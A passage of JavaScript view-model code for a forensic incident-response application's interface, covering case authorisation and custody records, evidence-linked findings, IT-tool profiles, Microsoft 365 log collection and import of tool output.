      knCustodian: s.knCustodian || '', knSetCustodian: set('knCustodian'), knOwner: s.knOwner || '', knSetOwner: set('knOwner'), knConsent: s.knConsent || '', knSetConsent: set('knConsent'),
      knConsentNote: s.knConsentNote || '', knSetConsentNote: set('knConsentNote'), knPersonalWarn: s.knOwner === 'The custodian personally' && s.knConsent === 'Company-owned, covered by the client\'s IT policy',
      mnAuthBy: s.mnAuthBy || '', mnSetAuthBy: set('mnAuthBy'), mnAuthRole: s.mnAuthRole || '', mnSetAuthRole: set('mnAuthRole'), mnAuthHow: s.mnAuthHow || '', mnSetAuthHow: set('mnAuthHow'),
      mnAuthDate: s.mnAuthDate || '', mnSetAuthDate: set('mnAuthDate'), mnScope: s.mnScope || '', mnSetScope: set('mnScope'), mnNotScope: s.mnNotScope || '', mnSetNotScope: set('mnNotScope'),
      mnAuthDoc: s.mnAuthDoc || 'Optional. Copied into the matter and fingerprinted (SHA-256).', mnAttach: function () { self.mnAttach(cmNewKind === 'auth' ? cmM : null); },
      cmAuthRows: (function () { var a = cmM && cmM.auth; if (!a) { return [{ k: 'Authorised by', v: 'Not recorded yet', style: 'color: #a11b12; font-weight: 600;' }, { k: 'Scope', v: 'Not recorded yet', style: 'color: #a11b12; font-weight: 600;' }]; }
        return [['Authorised by', a.by + ' · ' + a.role], ['How', a.how + ' · ' + a.date], ['Proof', a.doc], ['In scope', a.scope], ['Not in scope', a.notScope]].map(function (r) { return { k: r[0], v: r[1], style: '' }; }); })(),
      cmAuthBadge: cmM && cmM.auth ? 'Complete' : 'Missing – collection locked',
      cmAuthBadgeStyle: 'font-size: 12px; font-weight: 600; padding: 3px 10px; border-radius: 999px; ' + (cmM && cmM.auth ? 'background: #e3f6e8; color: #1c6b31;' : 'background: #fdecea; color: #a11b12;'),
      cmEditAuth: function () { self.cmEditAuth(cmM, null); }, cmEditConsent: function () { self.cmEditAuth(cmM, cmK); }, cmFillIn: function () { self.cmEditAuth(cmM, cmM && cmM.auth ? cmK : null); },
      cmEditingAuth: cmNewKind === 'auth', cmEditingConsent: cmNewKind === 'consent', cmEditTitle: cmNewKind === 'consent' ? (cmK ? cmK.name : '') : (cmM ? cmM.name : ''),
      cmEditNeedsReason: cmNewKind === 'auth' ? !!(cmM && cmM.auth) : cmNewKind === 'consent' ? !!(cmK && cmK.consent) : false,
      cmReason: s.cmReason || '', cmSetReason: set('cmReason'),
      cmSaveAuth: function () { self.cmSaveAuth(cmM); }, cmSaveConsent: function () { self.cmSaveConsent(cmM, cmK); },
      cmCaseLocked: !!cmK && (cmK.block !== undefined ? !!cmK.block : (!(cmM && cmM.auth) || !cmK.consent)),
      cmLockText: !cmK ? '' : cmK.block ? cmK.block + ' Past runs and email checks can still be read, but no new collection can start.' : !(cmM && cmM.auth) ? 'The matter has no record of who authorised the work or its scope.' : 'This case has no custodian or basis for examining it. Runs and email checks can still be read, but no new collection can start.',
      cmConsentRows: (function () { var c = cmK && cmK.consent; if (!c) { return [{ k: 'Custodian', v: 'Not recorded yet', style: 'color: #a11b12; font-weight: 600;' }, { k: 'Basis', v: 'Not recorded yet', style: 'color: #a11b12; font-weight: 600;' }]; }
        return [['Custodian', c.custodian], ['Owned by', c.owner], ['Basis', c.basis], ['Notes', c.note]].map(function (r) { return { k: r[0], v: r[1], style: '' }; }); })(),
      cmChainText: cmK && cmK.custody && cmK.custody.length ? (cmK.chainOk === false ? 'Chain broken · ' + (cmK.chainCount || cmK.custody.length) + ' entries' : 'Chain verified · ' + (cmK.chainCount || cmK.custody.length) + ' entries') : 'No custody entries yet',
      cmChainSub: cmK && cmK.custody && cmK.custody.length ? (cmK.chainOk === false ? cmK.chainProblem + ' Entries from that point on cannot be trusted.' : 'Checked just now. Last entry ' + cmK.custody[cmK.custody.length - 1][0] + '.') : 'Entries start when the case is opened.',
      cmChainIcon: cmK && cmK.custody && cmK.custody.length ? (cmK.chainOk === false ? 'M6 6l12 12M18 6L6 18' : 'M5 12l4 4 10-10') : 'M12 8v5M12 16v.01',
      cmChainStyle: 'display: inline-flex; align-items: center; gap: 6px; font-weight: 600; ' + (cmK && cmK.custody && cmK.custody.length ? (cmK.chainOk === false ? 'color: #a11b12;' : 'color: #1c6b31;') : 'color: #636366;'),
      cmCustodyShow: !!s.cmCustody && !!(cmK && cmK.custody && cmK.custody.length), cmCustodyLabel: s.cmCustody ? 'Hide custody log' : 'Show custody log',
      cmToggleCustody: function () { self.setState({ cmCustody: !self.state.cmCustody }); },
      cmCustodyRows: cmK && cmK.custody ? cmK.custody.map(function (r) { return { when: r[0], who: r[1], what: r[2], item: r[3], hash: r[4] }; }) : [], knMailbox: s.knMailbox || '', knSetMailbox: set('knMailbox'), knIsM365: s.knKind === 'M365', knNotM365: s.knKind !== 'M365', knIsMailbox: (s.knKind || 'Computer') === 'Mailbox',
      cmCreateClient: function () { self.cmCreate('client'); }, cmCreateMatter: function () { self.cmCreate('matter'); }, cmCreateCase: function () { self.cmCreate('case'); },
      cmFind: function () { self.say('Search all cases is the next step: an IP, domain, phone or account across every case, read-only, listed by case.'); },
      hasOpenCase: !!cmOpenX && s.screen !== 'cases' && s.screen !== 'upd' && s.screen !== 'settings',
      openCaseText: cmOpenX ? cmOpenX.c.name + ' › ' + cmOpenX.m.name + ' › ' + cmOpenX.k.name : '',
      caseBarStyle: 'display: flex; align-items: center; gap: 12px; min-height: 34px; padding: 0 16px; font-size: 13px; color: #ffffff; background: ' + (cmOpenX ? (cmOpenX.m.color || '#0a6cdb') : '#636366') + ';',
      goCases: function () { self.go('cases', { cmSel: cmOpenX ? 'k:' + cmOpenX.k.id : (CMX.length ? 'c:' + CMX[0].id : 'c:'), cmNew: '' }); }, closeCase: function () { self.cmCloseCase(); },
      homeNewCase: function () { self.go('cases', { cmNew: 'choose' }); }, homeQuick: function () { self.go('email', { eStage: 'pick', eQuick: true }); },
      homeCaseCount: CMX.filter(function (c) { return c.id !== '_none'; }).length + ' clients · ' + cmAll.length + ' cases' + (cmOpenX ? ' · 1 open' : ''),
      eWhere: s.eQuick || !cmOpenX ? 'Quick check · not linked to a case' : 'Saving to case: ' + cmOpenX.k.name,
      eCanAddToCase: !!cmOpenX && !!s.eQuick && s.eStage === 'report', eAddToCase: function () { self.eAddToCase(cmOpenX); }
    };


    // ===== findings (prototype: FD_SAMPLE; the app supplies the real ones through fdModel())
    var FDX = self.fdModel ? self.fdModel() : { findings: FD_SAMPLE, recs: FD_RECS, caseName: 'WORKSTATION-01 – incident trace' };
    var fdAll = FDX.findings.map(function (f) { var st = s.fdStatusX[f.id] || f.status; return Object.assign({}, f, { status: st }); });
    var fdCur = fdAll.filter(function (f) { return f.id === s.fdSel; })[0] || fdAll[0] || null;
    var fdChip = function (st) { var c = FD_STATUS[st] || FD_STATUS.hypothesis; return 'font-size: 12px; font-weight: 700; padding: 2px 9px; border-radius: 999px; color: ' + c[1] + '; background: ' + c[2] + ';'; };
    var recRow = function (id, sel) { var r = FDX.recs[id] || { when: '', source: id, what: '' }; return { when: r.when, source: r.source, what: r.what, pick: function () { self.setState({ fdRec: id }); },
      style: 'width: 100%; display: grid; grid-template-columns: 150px 150px minmax(0, 1fr); gap: 12px; align-items: baseline; padding: 10px 20px; border: 0; border-top: 1px solid #f0f0f3; text-align: left; font-size: 13px; line-height: 18px; ' + (sel === id ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;') }; };
    var fdRecId = s.fdRec || (fdCur ? (fdCur.for[0] || fdCur.against[0] || '') : '');
    var fdR = FDX.recs[fdRecId];
    var counts = { all: fdAll.length }; fdAll.forEach(function (f) { counts[f.status] = (counts[f.status] || 0) + 1; });
    var fdVals = {
      isFindings: s.screen === 'findings', fdCaseName: FDX.caseName, fdBack: function () { self.go('cases'); },
      fdFilters: [['all', 'All'], ['supported', 'Supported'], ['hypothesis', 'Hypothesis'], ['contradicted', 'Contradicted'], ['inconclusive', 'Inconclusive']].map(function (x) { var on = s.fdFilter === x[0];
        return { label: x[1] + ' ' + (counts[x[0]] || 0), pick: function () { self.setState({ fdFilter: x[0] }); }, style: 'min-height: 30px; padding: 0 11px; border-radius: 999px; font-size: 12px; ' + (on ? 'border: 0; background: #0a6cdb; color: #ffffff; font-weight: 600;' : 'border: 1px solid #c6c6c8; background: #ffffff;') }; }),
      fdList: fdAll.filter(function (f) { return s.fdFilter === 'all' || f.status === s.fdFilter; }).map(function (f) { var sel = fdCur && f.id === fdCur.id;
        return { status: (FD_STATUS[f.status] || FD_STATUS.hypothesis)[0], chip: fdChip(f.status), text: f.text, meta: f.no + ' · ' + f.for.length + ' for · ' + f.against.length + ' against',
          review: f.origin === 'tool' && f.history.length === 1 ? 'Suggested by the tool · needs your decision' : f.reviewed, reviewColor: /^Reviewed/.test(f.reviewed) ? '#1c6b31' : '#636366',
          open: function () { self.setState({ fdSel: f.id, fdRec: '' }); },
          style: 'width: 100%; display: flex; flex-direction: column; gap: 6px; padding: 12px 16px; border: 0; border-bottom: 1px solid #f0f0f3; text-align: left; ' + (sel ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: #ffffff;') }; }),
      fdNew: function () { self.setState({ fdEdit: 'new', fdEditStatus: 'hypothesis', fdStmtIn: '', fdWhyIn: '', fdAltIn: '', fdReasonIn: '', fdErr: '', fdReviewing: false, fdPick: '' }); },
      fdEditing: !!s.fdEdit, fdEditNew: s.fdEdit === 'new', fdEditNeedsReason: s.fdEdit === 'status',
      fdEditTitle: s.fdEdit === 'new' ? 'New finding · starts as a hypothesis' : (fdCur ? fdCur.no + ': set to ' + (FD_STATUS[s.fdEditStatus] || FD_STATUS.hypothesis)[0] : ''),
      fdStmtIn: s.fdStmtIn || '', fdSetStmt: set('fdStmtIn'), fdWhyIn: s.fdWhyIn || '', fdSetWhy: set('fdWhyIn'), fdAltIn: s.fdAltIn || '', fdSetAlt: set('fdAltIn'), fdReasonIn: s.fdReasonIn || '', fdSetReason: set('fdReasonIn'), fdErr: s.fdErr || '',
      fdSave: function () { self.fdSave(fdCur); }, fdCancel: function () { self.setState({ fdEdit: '', fdReviewing: false, fdPick: '', fdErr: '' }); },
      fdReviewing: !!s.fdReviewing, fdReviewWho: 'signed as you, ' + (FDX.me || 'this Windows user'), fdCommentIn: s.fdCommentIn || '', fdSetComment: set('fdCommentIn'),
      fdDecisions: ['Agree', 'Disagree'].map(function (d) { var on = (s.fdDecision || 'Agree') === d; return { label: d, on: on, pick: function () { self.setState({ fdDecision: d }); }, style: 'min-height: 34px; padding: 0 16px; border-radius: 999px; font-size: 13px; font-weight: 600; ' + (on ? 'border: 0; background: #0a6cdb; color: #ffffff;' : 'border: 1px solid #c6c6c8; background: #ffffff;') }; }),
      fdSaveReview: function () { self.fdSaveReview(fdCur); },
      fdPicking: !!s.fdPick, fdNotPicking: !s.fdPick, fdPickHead: fdCur ? 'LINK A RECORD THAT ' + (s.fdPick === 'against' ? 'SPEAKS AGAINST ' : 'SUPPORTS ') + fdCur.no : '',
      fdSearch: s.fdSearch || '', fdSetSearch: function (e) { var v = e && e.target ? e.target.value : e; self.setState({ fdSearch: v }); self.fdSearchRecords(v); },
      fdCands: (s.fdCands || []).filter(function (c) { return !fdCur || (fdCur.for.indexOf(c.ref) < 0 && fdCur.against.indexOf(c.ref) < 0); }).map(function (c) { return { when: c.when || 'no time', kind: c.kind, source: c.source, what: c.what, link: function () { self.fdLink(fdCur, s.fdPick, c); } }; }),
      fdNoCands: !!s.fdPick && !(s.fdCands || []).length,
      fdNo: fdCur ? fdCur.no : '', fdText: fdCur ? fdCur.text : 'No findings yet',
      fdOrigin: fdCur && fdCur.origin === 'tool' ? { text: 'Suggested by the incident trace · rule: ' + fdCur.rule, style: 'font-size: 12px; font-weight: 600; padding: 3px 10px; border-radius: 999px; background: #e8f1fc; color: #0a4fa3;' } : { text: 'Written by the examiner', style: 'font-size: 12px; font-weight: 600; padding: 3px 10px; border-radius: 999px; background: #e5e5ea; color: #3c3c43;' },
      fdStatuses: ['hypothesis', 'supported', 'contradicted', 'inconclusive'].map(function (st) { var on = s.fdEdit === 'status' ? s.fdEditStatus === st : fdCur && fdCur.status === st; var c = FD_STATUS[st];
        return { label: c[0], on: !!on, pick: function () { if (!fdCur) { return; } self.setState({ fdEdit: 'status', fdEditStatus: st, fdWhyIn: fdCur.why, fdAltIn: fdCur.alt, fdReasonIn: '', fdErr: '', fdReviewing: false, fdPick: '' }); }, style: 'min-height: 34px; padding: 0 14px; border-radius: 999px; font-size: 13px; font-weight: 600; ' + (on ? 'border: 0; background: ' + c[2] + '; color: ' + c[1] + '; box-shadow: inset 0 0 0 2px ' + c[1] + ';' : 'border: 1px solid #c6c6c8; background: #ffffff; color: #3c3c43;') }; }),
      fdWhy: fdCur ? fdCur.why : '', fdAlt: fdCur ? fdCur.alt : '',
      fdFor: fdCur ? fdCur.for.map(function (id) { return recRow(id, fdRecId); }) : [], fdAgainst: fdCur ? fdCur.against.map(function (id) { return recRow(id, fdRecId); }) : [],
      fdForCount: fdCur ? fdCur.for.length : 0, fdAgainstCount: fdCur ? fdCur.against.length : 0, fdNoFor: !!fdCur && !fdCur.for.length, fdNoAgainst: !!fdCur && !fdCur.against.length,
      fdAddFor: function () { self.fdStartPick('for'); }, fdAddAgainst: function () { self.fdStartPick('against'); },
      fdHistory: fdCur ? fdCur.history.map(function (h) { return { v: h[0], when: h[1], text: h[2] }; }).reverse() : [],
      fdReviewLabel: fdCur && /^Reviewed/.test(fdCur.reviewed) ? 'Review again…' : 'Mark reviewed…', fdReview: function () { self.setState({ fdReviewing: true, fdEdit: '', fdPick: '', fdDecision: 'Agree', fdCommentIn: '', fdErr: '' }); },
      fdRecTitle: fdR ? fdR.source : 'Pick a record', fdRecRows: fdR ? fdR.rows.map(function (r) { return { k: r[0], v: r[1], style: /SHA|Record number|HostUrl|Referrer/.test(r[0]) ? 'font-family: ui-monospace, Consolas, monospace; font-size: 12px;' : '' }; }) : [],
      fdRecSide: !fdR ? { text: '', style: 'display: none;' } : fdCur && fdCur.against.indexOf(fdRecId) >= 0 ? { text: 'Speaks against ' + fdCur.no, style: 'font-size: 12px; font-weight: 700; color: #a11b12;' } : { text: 'Supports ' + (fdCur ? fdCur.no : ''), style: 'font-size: 12px; font-weight: 700; color: #1c6b31;' },
      fdOpenSource: function () { self.say('Opens the copy in the case folder, never the original on the computer (prototype).'); },
      fdRecNote: 'Shown exactly as the source records it. Times are converted for display only; the copy is never changed.',
      cmFindings: function () { self.fdOpen(cmM, cmK); }, cmFindingsLabel: 'Findings' + (cmK && cmK.findingsCount !== undefined ? ' · ' + cmK.findingsCount : ' · ' + fdAll.length)
    };

    // ===== IT profiles (prototype: IT_PROFILES; the app supplies the real ones through itModel())
    var ITX = self.itModel ? self.itModel() : { profiles: IT_PROFILES, catalog: IT_CATALOG, found: IT_FOUND, catVer: '2026.11.27 · 26 apps', catSrc: 'Public catalog 2026.11.27 · Elemental additions 2026.11.27' };
    var itCur = ITX.profiles.filter(function (p) { return p.id === s.itSel; })[0] || ITX.profiles[0] || null;
    var itGroupOf = {}; ITX.catalog.forEach(function (g) { g[1].forEach(function (a) { itGroupOf[a[0]] = [g[0], a[2]]; }); });
    var itPicked = function (id) { return s.itPick[id] !== undefined ? s.itPick[id] : IT_MINE.indexOf(id) >= 0; };
    var IT_STEPS = [['Who you are', 'Your IT tools, so traceCORE can tell them apart from an attacker\'s.'], ['The tools you use', 'Tick what your team installs or runs on the computers it looks after. Remote-support and management tools are matched to your own instance; the rest to the real publisher.'], ['Found on this PC', 'traceCORE looked at this PC (read only) for the tools you ticked. Confirm what is yours.'], ['Name and use', 'Give the profile a name and choose which clients it applies to.']];
    var itVals = {
      itProfiles: ITX.profiles.map(function (p) { var on = itCur && p.id === itCur.id; return { name: p.name, sub: p.tools.length + ' tools · ' + p.usedBy, badge: p.badge, pick: function () { self.setState({ itSel: p.id }); },
        badgeStyle: 'align-self: flex-start; font-size: 11px; font-weight: 600; padding: 2px 8px; border-radius: 999px; background: ' + (/private/.test(p.badge) ? '#e8f1fc; color: #0a4fa3;' : '#e5e5ea; color: #3c3c43;'),
        style: 'width: 100%; display: flex; flex-direction: column; gap: 4px; padding: 12px 18px; border: 0; border-bottom: 1px solid #f0f0f3; text-align: left; ' + (on ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: #ffffff;') }; }),
      itName: itCur ? itCur.name : '', itKind: itCur ? itCur.kind : '', itUsedBy: itCur ? itCur.usedBy : '',
      itTools: itCur ? itCur.tools.map(function (t) { var g = itGroupOf[t[1]] || ['', 'publisher']; var inst = g[1] === 'instance';
        return { name: t[0], group: g[0], rule: inst ? 'Your instance · ' + t[2] : 'Signed by the publisher', ruleStyle: 'font-size: 12px; font-weight: 600; color: ' + (inst ? '#0a4fa3' : '#3c3c43') + ';', value: t[3], source: t[4] }; }) : [],
      itCatVer: ITX.catVer, itCatSrc: ITX.catSrc, itCatUpdate: function () { self.itCatUpdate(); },
      itWizard: function () { self.itStartWizard(null, 1); }, itDetect: function () { self.itStartWizard(itCur, 2); }, itAddTool: function () { self.itStartWizard(itCur, 2); },
      itDetectLabel: itCur && itCur.source === 'elemental' ? 'Detect on this PC (new copy)' : 'Detect again on this PC', itAddLabel: itCur && itCur.source === 'elemental' ? 'Copy and edit…' : 'Add a tool…',
      itCanDefault: !!itCur && !itCur.isDefault, itMakeDefault: function () { if (itCur) { self.itMakeDefault(itCur); } }, itExport: function () { if (itCur) { self.itExport(itCur); } },
      isItWiz: s.screen === 'itwiz', itStep1: s.itStep === 1, itStep2: s.itStep === 2, itStep3: s.itStep === 3, itStep4: s.itStep === 4,
      itSteps: IT_STEPS.map(function (x, i) { var n = i + 1, on = s.itStep === n, done = s.itStep > n; return { n: done ? '✓' : String(n), label: x[0],
        style: 'display: flex; align-items: center; gap: 10px; min-height: 40px; padding: 0 8px; border-radius: 10px; font-size: 14px; ' + (on ? 'background: #e8f1fc; font-weight: 700;' : 'color: ' + (done ? '#1c6b31' : '#3c3c43') + ';'),
        numStyle: 'flex: none; width: 24px; height: 24px; border-radius: 50%; display: inline-flex; align-items: center; justify-content: center; font-size: 12px; font-weight: 700; ' + (on ? 'background: #0a6cdb; color: #ffffff;' : done ? 'background: #e3f6e8; color: #1c6b31;' : 'background: #e5e5ea; color: #3c3c43;') }; }),
      itStepTitle: (IT_STEPS[s.itStep - 1] || IT_STEPS[0])[0], itStepText: (IT_STEPS[s.itStep - 1] || IT_STEPS[0])[1],
      itRoles: [['msp', 'Managed service provider', 'You look after several companies\' computers. Your tools are on all of them.'], ['inhouse', 'In-house IT', 'You run IT for one organisation.'], ['examiner', 'Independent examiner', 'You examine computers but do not manage them. You can still add each client\'s own IT later.']].map(function (r) { var on = s.itRole === r[0];
        return { label: r[1], text: r[2], pick: function () { self.setState({ itRole: r[0] }); }, style: 'flex: 1 1 240px; display: flex; flex-direction: column; gap: 6px; padding: 16px 18px; border-radius: 16px; text-align: left; background: #ffffff; ' + (on ? 'border: 0; box-shadow: inset 0 0 0 2px #0a6cdb;' : 'border: 1px solid #c6c6c8;') }; }),
      itCatGroups: ITX.catalog.map(function (g) { return { title: g[0].toUpperCase(), apps: g[1].map(function (a) { return { name: a[1], match: a[2] === 'instance' ? 'your instance' : 'publisher', on: itPicked(a[0]), toggle: function () { var x = Object.assign({}, self.state.itPick); x[a[0]] = !itPicked(a[0]); self.setState({ itPick: x }); } }; }) }; }),
      itFound: ITX.found.filter(function (f) { return itPicked(f[0]); }).map(function (f) { var miss = f[2].indexOf('Not installed') >= 0 || f[2].indexOf('Not found') >= 0; var flds = (f[5] || []).map(function (fd) { var key = f[0] + '.' + fd.Key; var v = s.itVals[key] !== undefined ? s.itVals[key] : (fd.Value || ''); return { label: fd.Label, value: v, set: function (e) { var x = Object.assign({}, self.state.itVals); x[key] = e.target.value; self.setState({ itVals: x }); } }; });
        return { name: f[1], state: f[2], stateColor: miss ? '#5c3b00' : '#1c6b31', what: f[3], value: f[4], fields: flds, hasFields: flds.length > 0, noFields: flds.length === 0, on: s.itFoundOff[f[0]] !== undefined ? !s.itFoundOff[f[0]] : !miss,
        toggle: function () { var x = Object.assign({}, self.state.itFoundOff); var cur = x[f[0]] !== undefined ? x[f[0]] : miss; x[f[0]] = !cur; self.setState({ itFoundOff: x }); } }; }),
      itNameIn: s.itNameIn, itSetName: set('itNameIn'), itUseFor: s.itUseFor, itSetUseFor: set('itUseFor'),
      itBackLabel: s.itStep === 1 ? 'Skip for now' : 'Back', itNextLabel: s.itStep === 4 ? 'Save the profile' : 'Next',
      itBack: function () { if (s.itStep === 1) { self.itSkip(); return; } self.setState({ itStep: s.itStep - 1 }); },
      itNext: function () { if (s.itStep === 4) { self.itSave(); return; } if (s.itStep === 2) { self.itDetectRun(); } self.setState({ itStep: s.itStep + 1 }); },
      cmItChips: (cmC && cmC.itProfiles ? cmC.itProfiles : ['Elemental Enterprise – MSP (default)']).map(function (n) { return { name: n }; }),
      cmItAdd: function () { self.setState({ cmItEditing: true, cmItPick: (cmC && cmC.itIds) ? cmC.itIds.slice() : [] }); }, cmItEditing: !!s.cmItEditing, cmItCancel: function () { self.setState({ cmItEditing: false }); },
      cmItOptions: ITX.profiles.map(function (p) { var on = (s.cmItPick || []).indexOf(p.id) >= 0; return { name: p.name + (p.isDefault ? ' (default)' : ''), on: on, toggle: function () { var x = (self.state.cmItPick || []).slice(); var i = x.indexOf(p.id); if (i >= 0) { x.splice(i, 1); } else { x.push(p.id); } self.setState({ cmItPick: x }); } }; }),
      cmItSave: function () { self.itAssign(cmC, s.cmItPick || []); }
    };




    // ===== Microsoft 365 (prototype: M3_SAMPLE; the app supplies the real one through m3Model())
    var M3X = self.m3Model ? self.m3Model() : M3_SAMPLE;
    var m3Cur = M3X.items.filter(function (x) { return x.id === s.m3Sel; })[0] || M3X.items[0] || null;
    var m3On = M3X.items.filter(function (x) { return !s.m3Off[x.id]; });
    var m3Signed = s.m3Step === 'in';
    var m3Vals = {
      isM365: s.screen === 'm365', m3CaseName: M3X.caseName, m3Scope: M3X.scope, m3Back: function () { self.go('cases'); },
      m3IsOut: s.m3Step === 'out', m3IsCode: s.m3Step === 'code', m3IsIn: m3Signed, m3Code: M3X.code, m3Who: M3X.who, m3Tenant: M3X.tenant, m3Granted: M3X.granted,
      m3SignChip: m3Signed ? { text: 'SIGNED IN', style: 'font-size: 11px; font-weight: 700; padding: 3px 10px; border-radius: 999px; color: #1c6b31; background: #e3f6e8;' } : s.m3Step === 'code' ? { text: 'WAITING', style: 'font-size: 11px; font-weight: 700; padding: 3px 10px; border-radius: 999px; color: #0858b3; background: #e8f1fc;' } : { text: 'NOT SIGNED IN', style: 'font-size: 11px; font-weight: 700; padding: 3px 10px; border-radius: 999px; color: #636366; background: #f2f2f7;' },
      m3Start: function () { self.m3SignIn(); }, m3Cancel: function () { self.setState({ m3Step: 'out' }); }, m3SignOut: function () { self.m3SignOut(); },
      m3From: s.m3From, m3To: s.m3To, m3SetFrom: function (e) { self.setState({ m3From: e.target.value }); }, m3SetTo: function (e) { self.setState({ m3To: e.target.value }); },
      m3Items: M3X.items.map(function (x) { var on = !s.m3Off[x.id], sel = s.m3Sel === x.id;
        return { name: x.name, sub: x.sub, state: x.state, tick: on ? '✓' : '',
          chip: 'flex: none; align-self: center; font-size: 11px; font-weight: 700; padding: 2px 9px; border-radius: 999px; ' + (x.warn ? 'color: #5c3b00; background: #fff0d1;' : 'color: #3c3c43; background: #f2f2f7;'),
          box: 'width: 20px; height: 20px; border-radius: 6px; display: grid; place-items: center; font-size: 12px; font-weight: 700; color: #ffffff; border: 2px solid ' + (on ? '#0a6cdb' : '#c6c6c8') + '; background: ' + (on ? '#0a6cdb' : '#ffffff') + ';',
          pick: function () { var o = copy(s.m3Off); if (sel) { o[x.id] = !o[x.id]; } self.setState({ m3Sel: x.id, m3Off: o }); },
          style: 'width: 100%; display: grid; grid-template-columns: 24px minmax(0, 1fr) auto; gap: 12px; align-items: start; padding: 10px 20px; border: 0; border-top: 1px solid #f0f0f3; text-align: left; font-size: 13px; line-height: 18px; ' + (sel ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;') }; }),
      m3RangeNote: 'Microsoft keeps sign-ins and directory changes for 7 days (30 with Entra ID P1) and the audit log for 180 days: collect as early as possible.',
      m3CollectLabel: m3On.length ? 'Collect ' + m3On.length + ' item' + (m3On.length === 1 ? '' : 's') : 'Collect',
      m3Collect: function () { if (!m3Signed) { self.setState({ toast: 'Sign in to the client’s tenant first.' }); return; } if (!m3On.length) { return; } self.m3Run(m3On); },
      m3Runs: M3X.runs.map(function (r) { return { title: r.title, sub: r.sub, parts: r.parts.map(function (p) { var ok = p[0] === 'ok', run = p[0] === 'run';
        return { icon: ok ? '✓' : run ? '…' : '!', name: p[1], note: p[2], count: p[3], countStyle: ok ? '' : 'color: #5c3b00;',
          dot: 'width: 18px; height: 18px; border-radius: 50%; display: grid; place-items: center; font-size: 11px; font-weight: 700; color: #ffffff; background: ' + (ok ? '#34a853' : run ? '#0a6cdb' : '#f0a020') + ';' }; }) }; }), m3NoRuns: !M3X.runs.length,
      m3DetKind: 'WHAT THIS READS', m3DetTitle: m3Cur ? m3Cur.name : '', m3DetText: m3Cur ? m3Cur.det[0] : '',
      m3DetRows: m3Cur ? m3Cur.det[1].map(function (r) { return { k: r[0], v: r[1], style: /Read from|Looks for/.test(r[0]) ? 'font-family: ui-monospace, Consolas, monospace; font-size: 12px;' : '' }; }) : [],
      m3Scopes: M3X.scopes.map(function (x) { return { scope: x[0], why: x[1] }; }),
      cmIsM365: !!(cmK && (cmK.kind === 'M365' || cmK.kind === 'Microsoft 365')), cmM365: function () { self.m3Open(cmM, cmK); }
    };
    // ===== import tool output (prototype: IM_SAMPLE; the app supplies the real one through imModel())
    var IMX = self.imModel ? self.imModel() : IM_SAMPLE;
    var imFmtN = function (n) { return String(n).replace(/\B(?=(\d{3})+(?!\d))/g, ','); };
    var IM_LV = { critical: ['#ffffff', '#c5221f'], high: ['#7a140c', '#fbd3cf'], medium: ['#5c3b00', '#fff0d1'], low: ['#3c3c43', '#e5e5ea'], informational: ['#636366', '#f2f2f7'] };
    var imLvChip = function (l) { var c = IM_LV[l] || IM_LV.low; return 'font-size: 11px; font-weight: 700; padding: 2px 8px; border-radius: 999px; color: ' + c[0] + '; background: ' + c[1] + ';'; };
    var imCur = IMX.files.filter(function (f) { return f.id === s.imSel; })[0] || IMX.files[0] || null;
    var imOnList = IMX.files.filter(function (f) { return f.kind !== 'no' && !s.imOff[f.id]; });
    var imRecs = imOnList.reduce(function (a, f) { return a + f.rows; }, 0);
    var imDet = imOnList.filter(function (f) { return f.kind === 'det'; }).reduce(function (a, f) { return a + f.levels.reduce(function (b, l) { return b + (l[0] === 'critical' || l[0] === 'high' ? l[1] : 0); }, 0); }, 0);
    var imVals = {
      isImport: s.screen === 'import', imCaseName: IMX.caseName, imScope: IMX.scope, imBack: function () { self.go('cases'); }, imPath: IMX.path || 'Nothing chosen yet.',
      imPickFile: function () { self.imPick('file'); }, imPickFolder: function () { self.imPick('folder'); },
      imFoundNote: IMX.files.length ? IMX.files.filter(function (f) { return f.kind !== 'no'; }).length + ' of ' + IMX.files.length + ' files can be read · untick any you do not want' : '',
      imFiles: IMX.files.map(function (f) { var on = s.imSel === f.id, use = f.kind !== 'no' && !s.imOff[f.id];
        return { name: f.name, sub: f.sub, format: f.format, zone: f.zone, rows: f.kind === 'no' ? '–' : imFmtN(f.rows), range: f.range, tick: use ? '\u2713' : '',
          chip: 'align-self: flex-start; font-size: 11px; font-weight: 700; padding: 2px 8px; border-radius: 999px; ' + (f.kind === 'det' ? 'color: #7a140c; background: #fdecea;' : f.kind === 'rec' ? 'color: #0858b3; background: #e8f1fc;' : 'color: #636366; background: #f2f2f7;'),
          box: 'width: 20px; height: 20px; border-radius: 6px; display: grid; place-items: center; font-size: 12px; font-weight: 700; color: #ffffff; border: 2px solid ' + (use ? '#0a6cdb' : '#c6c6c8') + '; background: ' + (use ? '#0a6cdb' : '#ffffff') + ';' + (f.kind === 'no' ? ' opacity: 0.4;' : ''),
          pick: function () { var o = copy(s.imOff); if (s.imSel === f.id && f.kind !== 'no') { o[f.id] = !o[f.id]; } self.setState({ imSel: f.id, imOff: o }); },
          style: 'width: 100%; display: grid; grid-template-columns: 24px minmax(0, 1.4fr) minmax(0, 1fr) 90px 150px; gap: 12px; align-items: start; padding: 10px 20px; border: 0; border-top: 1px solid #f0f0f3; text-align: left; font-size: 13px; line-height: 18px; ' + (on ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;') + (f.kind === 'no' ? ' color: #8e8e93;' : '') }; }),
      imWho: s.imWho, imOn: s.imOn, imOnWho: function (e) { self.setState({ imWho: e.target.value }); }, imOnOn: function (e) { self.setState({ imOn: e.target.value }); },
      imSummary: imOnList.length ? { text: imFmtN(imRecs) + ' records from ' + imOnList.length + ' file' + (imOnList.length === 1 ? '' : 's') + (imDet ? ', including ' + imDet + ' high or critical rule hits' : '') + '. The files are copied into the case, made read-only and fingerprinted; the timeline and the Compromise check are updated.', icon: 'M12 16V4M7 9l5-5 5 5M5 20h14', style: 'display: flex; gap: 10px; align-items: flex-start; padding: 12px 14px; border-radius: 12px; background: #e8f1fc; color: #0b3d75; font-size: 13px; line-height: 18px;' }
        : { text: 'Nothing to import: choose a file or folder traceCORE can read.', icon: 'M12 8v5M12 16v.01', style: 'display: flex; gap: 10px; align-items: flex-start; padding: 12px 14px; border-radius: 12px; background: #f2f2f7; color: #3c3c43; font-size: 13px;' },
